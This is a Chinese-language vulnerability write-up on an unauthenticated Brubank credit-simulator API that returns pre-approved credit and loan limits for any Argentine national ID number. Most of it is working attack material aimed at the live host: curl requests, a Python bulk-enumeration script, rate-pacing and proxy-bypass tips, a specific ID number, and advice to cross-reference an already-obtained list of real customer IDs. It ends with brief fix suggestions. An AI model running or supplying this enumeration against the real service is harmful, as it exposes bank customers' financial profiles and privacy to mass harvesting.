# Brubank simulador.brubank.com /api/evaluate — 匿名 DNI → 预批信贷额度 oracle

## 结论
`POST https://simulador.brubank.com/api/evaluate` 零鉴权，仅凭 DNI 返回
`offer.credit_card`（预批信用卡额度）与 `offer.loans`（贷款额度）。
额度只由 DNI 决定，与提交的 age / income / income_source / email 无关，
构成可按 DNI 批量枚举的个人金融画像 oracle。

严重度 medium：档位实测仅 0 / 187200 / 234000，且随机 DNI 与真实客户 DNI
同分布，判断为「按 DNI 的规则/评分映射」而非实时客户库精确取数。
价值在于把任意 DNI 变成可查询的授信画像输入，可与已获取的真实客户 DNI 清单交叉放大。

## 前置条件
- `https://simulador.brubank.com` 公网可达（Next.js 前端）。
- 无需账号 / Cookie / Token / 验证码 / CSRF / 特殊设备头。
- 任意 1–9 位整数 DNI（8 位为常态）。
- 本机有系统代理/代理池时：`curl --noproxy '*'`，Python 用
  `requests.Session().trust_env=False` 直连；否则会拿到代理页导致假 200 —— 本类第一误报源。
- 限速 ≥3s/请求。

## 0) 资产定位
```
GET https://simulador.brubank.com/form?type=tarjeta
→ 200 text/html，Next.js 信贷模拟表单页（DNI、年龄、收入、收入来源、邮箱）
```
同站前端页面：`/tu-tarjeta`（结果页）、`/sin-oferta`（额度 0 时）。

## 1) 单发定性
```bash
curl -sS --noproxy '*' -i \
  -X POST 'https://simulador.brubank.com/api/evaluate' \
  -H 'Content-Type: application/json' \
  --data '{"dni":30332662,"age":35,"income_source":"Trabajo en relación de dependencia","income":399999,"email":"qa.test@example.com"}'
```
响应：
```
HTTP/1.1 200 OK
{"offer":{"credit_card":234000,"loans":234000}}
```

## 2) 判据核心：额度与申报字段无关（证明不是前端/本地计算）
同一个 DNI，只改表单里的年龄/收入/职业/邮箱：
```bash
curl -sS --noproxy '*' -X POST 'https://simulador.brubank.com/api/evaluate' \
  -H 'Content-Type: application/json' \
  --data '{"dni":30332662,"age":70,"income_source":"Trabajo de forma independiente","income":3000000,"email":"qa.test@example.com"}'
```
→ `{"offer":{"credit_card":234000,"loans":234000}}`，与上一步逐字节相同。
再原样重发两次，结果稳定 ⇒ 后端按 DNI 查询/映射。

## 3) 判据核心：不同 DNI 命中不同档位（构成枚举 oracle）
换 DNI 后 `credit_card` 出现不同档：
- 234000 / 234000
- 234000 / 187200
- 187200 / 234000
- 0 / 0

同一 DNI 复测一致。连续约 60 次请求（间隔 3.2s）全程 200，无 429、无验证码、无
WAF 拦截 ⇒ 可批量化。

## 4) 字段语义确认（前端确为用户可见额度）
```bash
curl -sS --noproxy '*' 'https://simulador.brubank.com/tu-tarjeta'
```
页面文本含：
- `Tu límite disponible: $ <credit_card>`
- `También podés pedir un préstamo de hasta $ <loans>`

额度为 0 时前端跳转 `/sin-oferta`。

## 5) 边界行为（用于区分「接口挂了」与「参数不对」）
| 输入 | 结果 |
|---|---|
| dni=0 / 1 / null / 缺失 / 浮点 | 500，空体 |
| 缺 email | 500 |
| 7 位或 9 位整数 DNI | 200，正常返回 |
| 正常 8 位 DNI | 200，`offer.credit_card/loans` |

500 空体属于该接口的参数校验失败，不代表漏洞消失或接口下线。

## 6) 批量枚举写法（礼貌版）
```python
import json, time, requests
s = requests.Session(); s.trust_env = False
URL = "https://simulador.brubank.com/api/evaluate"
def offer(dni):
    body = {"dni": int(dni), "age": 35,
            "income_source": "Trabajo en relación de dependencia",
            "income": 399999, "email": "qa.test@example.com"}
    r = s.post(URL, json=body, timeout=20)
    if r.status_code != 200 or not r.text.strip():
        return None
    return r.json().get("offer")
for d in dni_list:
    print(d, offer(d)); time.sleep(3.2)
```

## 定级说明（避免误判）
- 实测 12 个真实客户 DNI → 6×234000 / 4×187200 / 2×0；
  8 个随机 DNI → 6×234000 / 1×187200 / 1×0，同一分布。
- 故本接口更像「按 DNI 的规则/评分映射」，不是精确读取某客户真实授信额。
  汇报时应写「匿名身份→授信额度画像 oracle」，不要写成「泄露真实客户精确额度」。
- 真正的放大面在于：配合已获取的真实客户 DNI 清单，可对客户群做额度画像筛选。

## 修复建议
- 在开户/客户校验前不要返回额度；至少要求已认证会话 + 验证码。
- 对 DNI 维度限流，并对返回额度做与申报收入的一致性校验。